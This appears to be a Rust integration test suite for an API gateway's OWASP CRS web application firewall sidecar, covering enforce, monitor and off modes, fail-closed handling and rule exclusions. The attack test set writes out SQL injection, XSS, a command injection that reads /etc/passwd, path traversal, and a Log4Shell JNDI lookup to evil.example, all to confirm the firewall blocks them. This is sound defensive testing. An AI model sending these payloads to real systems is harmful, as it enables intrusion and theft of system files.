//! WAF: the real Coraza + OWASP CRS v4 sidecar (`waf/aineb-waf`) behind a real gateway. Per-route modes
//! off / monitor / enforce, fail closed in enforce, no credentials sent to the WAF, and the staged rollout
//! story: monitor finds a false positive, an exclusion fixes it, the route is switched to enforce.
//! Writes results/phase13_waf_results.json.

use aineb_token::canary::hex;
use aineb_token::client::sign_request;
use aineb_token::revocation::Ra;
use aineb_token::server::*;
use aineb_token::{issue, Claims};
use ed25519_dalek::SigningKey;
use serde_json::{json, Value};
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{SocketAddr, TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::atomic::{AtomicUsize, Ordering::SeqCst};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

fn now() -> u64 {
    SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs()
}
struct Chk {
    group: &'static str,
    id: String,
    label: String,
    ok: bool,
    observed: String,
}
struct Out(Vec<Chk>);
impl Out {
    fn c(&mut self, group: &'static str, id: &str, label: &str, ok: bool, observed: impl std::fmt::Debug) {
        let observed = format!("{observed:?}");
        println!("[{}] {id:5} {label} -> {observed}", if ok { "PASS" } else { "FAIL" });
        self.0.push(Chk { group, id: id.into(), label: label.into(), ok, observed });
    }
}
fn tmpdir(tag: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("aineb-waf-{}-{tag}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}
fn free_port() -> u16 {
    TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port()
}

/// Upstream that counts the requests that reached it.
fn upstream(hits: Arc<AtomicUsize>) -> u16 {
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = l.local_addr().unwrap().port();
    thread::spawn(move || {
        for st in l.incoming().flatten() {
            let hits = hits.clone();
            thread::spawn(move || {
                let mut w = st.try_clone().unwrap();
                let _ = st.set_read_timeout(Some(Duration::from_secs(2)));
                let mut rd = BufReader::new(st);
                loop {
                    let mut x = String::new();
                    if rd.read_line(&mut x).unwrap_or(0) == 0 || x == "\r\n" {
                        break;
                    }
                }
                hits.fetch_add(1, SeqCst);
                let _ = w.write_all(b"HTTP/1.0 200 OK\r\nContent-Type: application/json\r\nContent-Length: 11\r\n\r\n{\"ok\":true}");
            });
        }
    });
    port
}

/// Stand-in sidecars for failure modes. `kind`: "record" (answers pass, keeps every request), "slow" (answers
/// after 2 s), "error" (HTTP 500), "garbage" (200 with a body that is not a verdict), "drip" (sends one byte
/// every 100 ms for 3 s).
fn fake_waf(kind: &'static str, seen: Arc<Mutex<Vec<String>>>) -> SocketAddr {
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = l.local_addr().unwrap();
    thread::spawn(move || {
        for st in l.incoming().flatten() {
            let seen = seen.clone();
            thread::spawn(move || {
                let mut st = st;
                let _ = st.set_read_timeout(Some(Duration::from_secs(2)));
                let mut buf = Vec::new();
                let mut chunk = [0u8; 4096];
                // read headers + Content-Length body
                loop {
                    match st.read(&mut chunk) {
                        Ok(0) | Err(_) => break,
                        Ok(n) => buf.extend_from_slice(&chunk[..n]),
                    }
                    if let Some(p) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        let head = String::from_utf8_lossy(&buf[..p]).to_lowercase();
                        let cl: usize = head.lines().find_map(|l| l.strip_prefix("content-length: ").and_then(|v| v.trim().parse().ok())).unwrap_or(0);
                        if buf.len() >= p + 4 + cl {
                            break;
                        }
                    }
                }
                seen.lock().unwrap().push(String::from_utf8_lossy(&buf).to_string());
                let ok = b"HTTP/1.0 200 OK\r\nContent-Type: application/json\r\n\r\n{\"block\":false,\"status\":0,\"rule_id\":0,\"rules\":[]}";
                match kind {
                    "record" => {
                        let _ = st.write_all(ok);
                    }
                    "slow" => {
                        thread::sleep(Duration::from_secs(2));
                        let _ = st.write_all(ok);
                    }
                    "error" => {
                        let _ = st.write_all(b"HTTP/1.0 500 Internal Server Error\r\n\r\n{\"block\":false}");
                    }
                    "garbage" => {
                        let _ = st.write_all(b"HTTP/1.0 200 OK\r\n\r\n{\"verdict\":\"fine\"}");
                    }
                    "drip" => {
                        for b in ok.iter().take(30) {
                            if st.write_all(&[*b]).is_err() {
                                break;
                            }
                            thread::sleep(Duration::from_millis(100));
                        }
                    }
                    _ => {}
                }
            });
        }
    });
    addr
}

fn waf_bin() -> Option<PathBuf> {
    let p = std::env::var("AINEB_WAF_BIN").map(PathBuf::from).unwrap_or_else(|_| Path::new(env!("CARGO_MANIFEST_DIR")).join("waf/aineb-waf"));
    p.exists().then_some(p)
}
struct Sidecar {
    child: Child,
    addr: String,
}
impl Drop for Sidecar {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}
fn sidecar(bin: &Path, extra_rules: Option<&Path>) -> Sidecar {
    let addr = format!("127.0.0.1:{}", free_port());
    let mut cmd = Command::new(bin);
    cmd.args(["-listen", &addr]).stdout(Stdio::null()).stderr(Stdio::null());
    if let Some(r) = extra_rules {
        cmd.args(["-rules", &r.to_string_lossy()]);
    }
    let child = cmd.spawn().unwrap();
    let end = Instant::now() + Duration::from_secs(20);
    while Instant::now() < end && TcpStream::connect(&addr).is_err() {
        thread::sleep(Duration::from_millis(50));
    }
    Sidecar { child, addr }
}

const SVC: [u8; 32] = [1u8; 32];
struct Env {
    dir: PathBuf,
    up: u16,
    hits: Arc<AtomicUsize>,
    ra: Arc<Ra>,
    token: String,
    key: SigningKey,
}
fn env() -> Env {
    let dir = tmpdir("env");
    let hits = Arc::new(AtomicUsize::new(0));
    let ra = Ra::start(SigningKey::from_bytes(&[9u8; 32]), Duration::from_millis(50));
    let key = SigningKey::from_bytes(&[21u8; 32]);
    let t = now();
    let token = issue(&SigningKey::from_bytes(&SVC), &Claims { kid: 1, iss: "idsvc".into(), aud: "gw".into(), tenant: "acme".into(), agent: "bot-1".into(), human: "alice@acme".into(), policy_class: 3, net_class: 1, risk: 0, cnf: key.verifying_key().to_bytes(), iat: t - 2, exp: t + 280, jti: [7; 16] });
    Env { up: upstream(hits.clone()), hits, ra, token, key, dir }
}
fn route(prefix: &str, waf: Option<&str>) -> Route {
    Route { prefix: prefix.into(), methods: vec![], effect: "read".into(), response_untrusted: false, response_sensitive: false, plant_canary: false, waf: waf.map(String::from) }
}
fn cfg(e: &Env, waf: Option<WafCfg>, routes: Vec<Route>) -> Config {
    Config {
        gw_id: "gw-1".into(),
        iss: "idsvc".into(),
        aud: "gw".into(),
        tenant: "acme".into(),
        listen: "127.0.0.1:0".into(),
        admin_listen: "127.0.0.1:0".into(),
        upstream: format!("127.0.0.1:{}", e.up),
        service_keys: vec![ServiceKey { kid: 1, pubkey: hex(SigningKey::from_bytes(&SVC).verifying_key().as_bytes()) }],
        revocation: Some(RevCfg { ra_addr: e.ra.addr.to_string(), ra_pubkey: hex(e.ra.vk().as_bytes()), stale_ms: 3000, ..Default::default() }),
        routes,
        limits: Lim { per_agent_rps: 0, ..Lim::default() },
        audit_dir: e.dir.join(format!("audit-{}", free_port())).to_string_lossy().to_string(),
        checkpoint_every: 50,
        waf,
        ..Default::default()
    }
}
fn wcfg(addr: &str, timeout_ms: u64) -> WafCfg {
    WafCfg { addr: addr.into(), timeout_ms, default_mode: "monitor".into() }
}
fn start(c: Config) -> Result<Server, String> {
    let s = Server::start(c, Secrets { audit_sk: [51; 32], mac_key: [52; 32], canary_key: [53; 32], honey_key: [54; 32], admin_token: "adm".into() })?;
    let end = Instant::now() + Duration::from_secs(5);
    while s.is_fenced() && Instant::now() < end {
        thread::sleep(Duration::from_millis(10));
    }
    Ok(s)
}

/// One signed request. `extra` headers are added after the credentials. Returns (status, json body, ms).
fn call(e: &Env, gw: &Server, method: &str, target: &str, body: &str, extra: &[(&str, &str)]) -> (u16, Value, f64) {
    let mut h = sign_request(&e.token, &e.key, method, target, "gw-1", body.as_bytes(), now());
    h.push(("User-Agent".into(), "agent/1.0".into()));
    h.push(("Accept".into(), "application/json".into()));
    if !body.is_empty() {
        h.push(("Content-Type".into(), "application/json".into()));
    }
    for (k, v) in extra {
        h.push((k.to_string(), v.to_string()));
    }
    let mut req = format!("{method} {target} HTTP/1.1\r\nHost: gw\r\nConnection: close\r\nContent-Length: {}\r\n", body.len());
    for (k, v) in &h {
        req.push_str(&format!("{k}: {v}\r\n"));
    }
    req.push_str("\r\n");
    req.push_str(body);
    let t = Instant::now();
    let mut s = TcpStream::connect(gw.addr).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    s.write_all(req.as_bytes()).unwrap();
    let mut out = String::new();
    let _ = s.read_to_string(&mut out);
    let ms = t.elapsed().as_secs_f64() * 1000.0;
    let code = out.split(' ').nth(1).and_then(|c| c.parse().ok()).unwrap_or(0);
    let v = out.split("\r\n\r\n").nth(1).and_then(|b| serde_json::from_str(b).ok()).unwrap_or(Value::Null);
    (code, v, ms)
}
fn admin(gw: &Server, path: &str) -> Value {
    let mut s = TcpStream::connect(gw.admin_addr).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
    s.write_all(format!("GET {path} HTTP/1.1\r\nHost: a\r\nAuthorization: Bearer adm\r\nConnection: close\r\n\r\n").as_bytes()).unwrap();
    let mut out = String::new();
    let _ = s.read_to_string(&mut out);
    out.split("\r\n\r\n").nth(1).and_then(|b| serde_json::from_str(b).ok()).unwrap_or(Value::Null)
}
fn metric(gw: &Server, k: &str) -> u64 {
    admin(gw, "/metrics")[k].as_u64().unwrap_or(u64::MAX)
}
fn waf_audit(gw: &Server) -> Vec<String> {
    admin(gw, "/audit/export")["records"].as_array().cloned().unwrap_or_default().iter().filter(|r| r["action"] == "waf").map(|r| r["decision"].as_str().unwrap_or("").to_string()).collect()
}

const SQLI: &str = "/enf/items?id=1%27%20OR%20%271%27%3D%271";
const BENIGN: &[(&str, &str, &str)] = &[
    ("GET", "/enf/items?id=42", ""),
    ("GET", "/enf/search?q=quarterly+report+2026", ""),
    ("POST", "/enf/users", r#"{"name":"Ana Lima","email":"ana@example.com","note":"Meeting at 10:30, room 4"}"#),
    ("POST", "/enf/orders", r#"{"sku":"A-100","qty":3,"price":19.99}"#),
    ("GET", "/enf/items?sort=desc&limit=50", ""),
    ("POST", "/enf/notes", r#"{"text":"Please review the Q3 numbers and send feedback by Friday."}"#),
    ("GET", "/enf/users/123/profile", ""),
    ("POST", "/enf/users", r#"{"name":"Siobhan O'Brien"}"#),
    ("POST", "/enf/notes", r#"{"text":"select the best option from the list and update the doc"}"#),
];

fn real_waf_checks(o: &mut Out, e: &Env, bin: &Path) {
    let g = "crs";
    let w = sidecar(bin, None);
    let gw = start(cfg(e, Some(wcfg(&w.addr, 500)), vec![route("/enf", Some("enforce")), route("/mon", Some("monitor")), route("/off", Some("off")), route("/def", None)])).unwrap();

    let h0 = e.hits.load(SeqCst);
    let mut fp = vec![];
    let mut lat = vec![];
    for (m, t, b) in BENIGN {
        let r = call(e, &gw, m, t, b, &[]);
        lat.push(r.2);
        if r.0 != 200 {
            fp.push((t.to_string(), r.0, r.1["rule_id"].clone()));
        }
    }
    o.c(g, "W1", "9 ordinary agent API requests (JSON bodies, an apostrophe, the word 'select') pass the enforcing WAF and reach the upstream", fp.is_empty() && e.hits.load(SeqCst) - h0 == BENIGN.len(), &fp);

    let attacks: &[(&str, &str, &str, &str, (&str, &str))] = &[
        ("W2", "SQL injection in the query string", "GET", SQLI, ("", "")),
        ("W3", "XSS in a JSON body", "POST", "/enf/comments", ("", "")),
        ("W4", "command injection (;cat /etc/passwd)", "GET", "/enf/run?cmd=%3Bcat%20/etc/passwd", ("", "")),
        ("W5", "path traversal in a parameter", "GET", "/enf/files?name=../../../../etc/passwd", ("", "")),
        ("W6", "Log4Shell JNDI lookup in a header", "GET", "/enf/items", ("X-Api-Version", "${jndi:ldap://evil.example/a}")),
    ];
    for (id, what, m, t, hdr) in attacks {
        let body = if *id == "W3" { r#"{"text":"<script>alert(1)</script>"}"# } else { "" };
        let extra: Vec<(&str, &str)> = if hdr.0.is_empty() { vec![] } else { vec![*hdr] };
        let before = e.hits.load(SeqCst);
        let r = call(e, &gw, m, t, body, &extra);
        o.c(g, id, &format!("enforce: {what} blocked with 403 before the upstream"), r.0 == 403 && r.1["error"] == "waf_blocked" && e.hits.load(SeqCst) == before, (r.0, r.1["rule_id"].clone()));
    }

    let before = (e.hits.load(SeqCst), metric(&gw, "waf_would_block"));
    let r = call(e, &gw, "GET", &SQLI.replace("/enf", "/mon"), "", &[]);
    let after = (e.hits.load(SeqCst), metric(&gw, "waf_would_block"));
    o.c(g, "W7", "monitor: the same SQL injection is forwarded, counted as would-block and audited", r.0 == 200 && after.0 == before.0 + 1 && after.1 == before.1 + 1 && waf_audit(&gw).iter().any(|d| d.starts_with("would_block:")), (r.0, before, after));
    let before = metric(&gw, "waf_would_block");
    let r = call(e, &gw, "GET", &SQLI.replace("/enf", "/def"), "", &[]);
    o.c(g, "W8", "route with no mode uses waf.default_mode (monitor here)", r.0 == 200 && metric(&gw, "waf_would_block") == before + 1, r.0);
    let before = metric(&gw, "waf_inspected");
    let r = call(e, &gw, "GET", &SQLI.replace("/enf", "/off"), "", &[]);
    o.c(g, "W9", "off: the WAF is not asked at all", r.0 == 200 && metric(&gw, "waf_inspected") == before, r.0);

    // unauthenticated requests never reach the WAF (it only sees traffic that already passed token + PoP)
    let before = metric(&gw, "waf_inspected");
    let mut s = TcpStream::connect(gw.addr).unwrap();
    s.write_all(format!("GET {SQLI} HTTP/1.1\r\nHost: gw\r\nConnection: close\r\n\r\n").as_bytes()).unwrap();
    let mut out = String::new();
    let _ = s.read_to_string(&mut out);
    o.c(g, "W10", "unauthenticated SQL injection: 401 from the gateway, the WAF is never asked", out.starts_with("HTTP/1.1 401") && metric(&gw, "waf_inspected") == before, out.lines().next().unwrap_or(""));

    let blocks = waf_audit(&gw).iter().filter(|d| d.starts_with("block:")).count();
    o.c(g, "W11", "every enforce block is in the signed audit log with its CRS rule id", blocks == 5, blocks);

    lat.sort_by(|a, b| a.partial_cmp(b).unwrap());
    let p50 = lat[lat.len() / 2];
    o.c(g, "W12", "measured: end-to-end request time through gateway + WAF on loopback (p50 of the benign set, ms)", p50 < 250.0, format!("{p50:.1} ms"));
    gw.stop();
}

fn rollout_checks(o: &mut Out, e: &Env, bin: &Path) {
    let g = "rollout";
    // a legitimate "run SQL" tool: the CRS flags it, which is why routes start in monitor
    let sql_tool = r#"{"query":"SELECT name FROM users WHERE id = 1"}"#;
    let w = sidecar(bin, None);
    let gw = start(cfg(e, Some(wcfg(&w.addr, 500)), vec![route("/tools/sql", Some("monitor")), route("/enf", Some("enforce"))])).unwrap();
    let r = call(e, &gw, "POST", "/tools/sql", sql_tool, &[]);
    let audit = waf_audit(&gw);
    o.c(g, "R1", "stage 1 (monitor): the SQL tool still works, and the false positive shows up as would_block:<rule> in the audit log", r.0 == 200 && audit.iter().any(|d| d.starts_with("would_block:")), (r.0, audit));
    gw.stop();
    drop(w);

    // stage 2: exclusion for that route, then enforce
    let excl = e.dir.join("exclusions.conf");
    std::fs::write(&excl, "SecRule REQUEST_FILENAME \"@beginsWith /tools/sql\" \"id:1001,phase:1,pass,nolog,ctl:ruleRemoveById=942100\"\n").unwrap();
    let w = sidecar(bin, Some(&excl));
    let gw = start(cfg(e, Some(wcfg(&w.addr, 500)), vec![route("/tools/sql", Some("enforce")), route("/enf", Some("enforce"))])).unwrap();
    let r = call(e, &gw, "POST", "/tools/sql", sql_tool, &[]);
    o.c(g, "R2", "stage 2 (enforce + exclusion for that route): the SQL tool passes", r.0 == 200, (r.0, r.1.clone()));
    let r = call(e, &gw, "GET", SQLI, "", &[]);
    o.c(g, "R3", "the exclusion is scoped: SQL injection on other routes is still blocked", r.0 == 403 && r.1["error"] == "waf_blocked", r.0);
    let r = call(e, &gw, "POST", "/tools/sql", r#"{"query":"<script>alert(1)</script>"}"#, &[]);
    o.c(g, "R4", "the exclusion removes one rule only: XSS sent to the SQL tool is still blocked", r.0 == 403, r.0);
    gw.stop();
}

fn failure_checks(o: &mut Out, e: &Env, bin: Option<&Path>) {
    let g = "fail-closed";
    let seen = Arc::new(Mutex::new(vec![]));
    let rec = fake_waf("record", seen.clone());
    let gw = start(cfg(e, Some(wcfg(&rec.to_string(), 300)), vec![route("/enf", Some("enforce"))])).unwrap();
    let r = call(e, &gw, "POST", "/enf/x?y=1", r#"{"a":1}"#, &[("Cookie", "session=abc")]);
    let got = seen.lock().unwrap().last().cloned().unwrap_or_default();
    let v: Value = got.split("\r\n\r\n").nth(1).and_then(|b| serde_json::from_str(b).ok()).unwrap_or(Value::Null);
    let names: Vec<String> = v["headers"].as_array().cloned().unwrap_or_default().iter().map(|h| h[0].as_str().unwrap_or("").to_string()).collect();
    let leaked: Vec<&String> = names.iter().filter(|n| n.starts_with("x-aineb") || *n == "x-agent-token" || *n == "authorization").collect();
    o.c(g, "F1", "the WAF gets method, URI, headers and body, but never the token, proof of possession or approval headers", r.0 == 200 && leaked.is_empty() && names.iter().any(|n| n == "cookie") && v["uri"] == "/enf/x?y=1" && v["body_b64"] == "eyJhIjoxfQ==", (r.0, &names));
    gw.stop();

    for (id, kind, what) in [("F2", "error", "WAF answers HTTP 500"), ("F3", "garbage", "WAF answers 200 without a verdict"), ("F4", "slow", "WAF answers after 2 s (timeout 300 ms)"), ("F5", "drip", "WAF drips one byte every 100 ms")] {
        let a = fake_waf(kind, Arc::new(Mutex::new(vec![])));
        let gw = start(cfg(e, Some(wcfg(&a.to_string(), 300)), vec![route("/enf", Some("enforce")), route("/mon", Some("monitor"))])).unwrap();
        let before = e.hits.load(SeqCst);
        let r = call(e, &gw, "GET", "/enf/items?id=42", "", &[]);
        let forwarded = e.hits.load(SeqCst) - before;
        o.c(g, id, &format!("enforce, {what}: 503 waf_unavailable, nothing forwarded, answered within 1 s"), r.0 == 503 && r.1["error"] == "waf_unavailable" && forwarded == 0 && r.2 < 1000.0, (r.0, forwarded, format!("{:.0} ms", r.2)));
        if id == "F2" {
            let r = call(e, &gw, "GET", "/mon/items?id=42", "", &[]);
            o.c(g, "F6", "monitor, WAF broken: the request is forwarded (monitor never blocks) and counted as a WAF error", r.0 == 200 && metric(&gw, "waf_errors") >= 2, (r.0, metric(&gw, "waf_errors")));
        }
        gw.stop();
    }
    let dead = format!("127.0.0.1:{}", free_port());
    let gw = start(cfg(e, Some(wcfg(&dead, 300)), vec![route("/enf", Some("enforce"))])).unwrap();
    let r = call(e, &gw, "GET", "/enf/items?id=42", "", &[]);
    o.c(g, "F7", "enforce, WAF not running: 503, not an allow", r.0 == 503, r.0);
    gw.stop();
    if let Some(bin) = bin {
        let w = sidecar(bin, None);
        let gw = start(cfg(e, Some(wcfg(&w.addr, 500)), vec![route("/enf", Some("enforce"))])).unwrap();
        let ok1 = call(e, &gw, "GET", "/enf/items?id=42", "", &[]).0;
        drop(w); // the real sidecar is killed while the gateway runs
        thread::sleep(Duration::from_millis(200));
        let r = call(e, &gw, "GET", "/enf/items?id=42", "", &[]);
        o.c(g, "F8", "real sidecar killed mid-run: the next enforce request gets 503", ok1 == 200 && r.0 == 503, (ok1, r.0));
        gw.stop();
    }
}

fn config_checks(o: &mut Out, e: &Env) {
    let g = "config";
    let r = start(cfg(e, None, vec![route("/enf", Some("enforce"))]));
    o.c(g, "C1", "a route set to enforce with no waf section: the gateway refuses to start (it would run uninspected)", r.as_ref().err().is_some_and(|m| m.contains("no waf section")), r.as_ref().err());
    let r = start(cfg(e, None, vec![route("/enf", Some("monitor"))]));
    o.c(g, "C2", "same for monitor", r.is_err(), r.as_ref().err());
    let r = start(cfg(e, Some(wcfg("127.0.0.1:9", 300)), vec![route("/enf", Some("block"))]));
    o.c(g, "C3", "unknown mode ('block') refused at start", r.as_ref().err().is_some_and(|m| m.contains("unknown waf mode")), r.as_ref().err());
    let r = start(cfg(e, Some(wcfg("10.1.2.3:8099", 300)), vec![route("/enf", Some("enforce"))]));
    o.c(g, "C4", "WAF address that is not loopback refused (the sidecar API has no authentication)", r.as_ref().err().is_some_and(|m| m.contains("loopback")), r.as_ref().err());
    let mut d = wcfg("127.0.0.1:9", 300);
    d.default_mode = "enforce".into();
    let r = start(cfg(e, Some(d), vec![route("/enf", None)]));
    let ok = match &r {
        Ok(gw) => {
            let c = call(e, gw, "GET", "/enf/items?id=42", "", &[]).0;
            gw.stop();
            c == 503
        }
        Err(_) => false,
    };
    o.c(g, "C5", "default_mode enforce applies to routes with no mode (and fails closed: nothing listens on :9)", ok, r.as_ref().err());
    let r = start(cfg(e, None, vec![route("/enf", None)]));
    o.c(g, "C6", "no waf section and no route asks for one: starts as before (WAF off)", r.is_ok(), r.as_ref().err());
    if let Ok(gw) = r {
        gw.stop();
    }
}

#[test]
fn waf() {
    let mut o = Out(Vec::new());
    let e = env();
    let bin = waf_bin();
    config_checks(&mut o, &e);
    failure_checks(&mut o, &e, bin.as_deref());
    match &bin {
        Some(b) => {
            real_waf_checks(&mut o, &e, b);
            rollout_checks(&mut o, &e, b);
        }
        None => o.c("crs", "W0", "waf/aineb-waf not built (cd waf && go build -o aineb-waf .): Coraza checks SKIPPED (not passed)", false, "missing"),
    }
    let failed: Vec<&Chk> = o.0.iter().filter(|c| !c.ok).collect();
    let mut groups: Vec<&str> = o.0.iter().map(|c| c.group).collect();
    groups.dedup();
    let by_group: Vec<Value> = groups.iter().map(|g| json!({"group": g, "checks": o.0.iter().filter(|c| c.group == *g).count(), "failed": o.0.iter().filter(|c| c.group == *g && !c.ok).count()})).collect();
    let doc = json!({
        "suite": "WAF: OWASP Coraza v3.3.3 + OWASP CRS v4 (coraza-coreruleset v4.24.0) sidecar behind the gateway, per-route off / monitor / enforce, fail closed",
        "environment": {"note": "one host, loopback; CRS paranoia level 1, inbound anomaly threshold 5; the attack and benign sets are small hand-picked samples, not a false-positive study"},
        "summary": {"total": o.0.len(), "failed": failed.len(), "skipped": bin.is_none(), "by_group": by_group},
        "checks": o.0.iter().map(|c| json!({"group": c.group, "id": c.id, "label": c.label, "ok": c.ok, "observed": c.observed})).collect::<Vec<_>>(),
    });
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("results");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("phase13_waf_results.json"), serde_json::to_string_pretty(&doc).unwrap()).unwrap();
    println!("\n{} checks, {} failed", o.0.len(), failed.len());
    assert!(failed.is_empty(), "failed: {:?}", failed.iter().map(|c| &c.id).collect::<Vec<_>>());
}
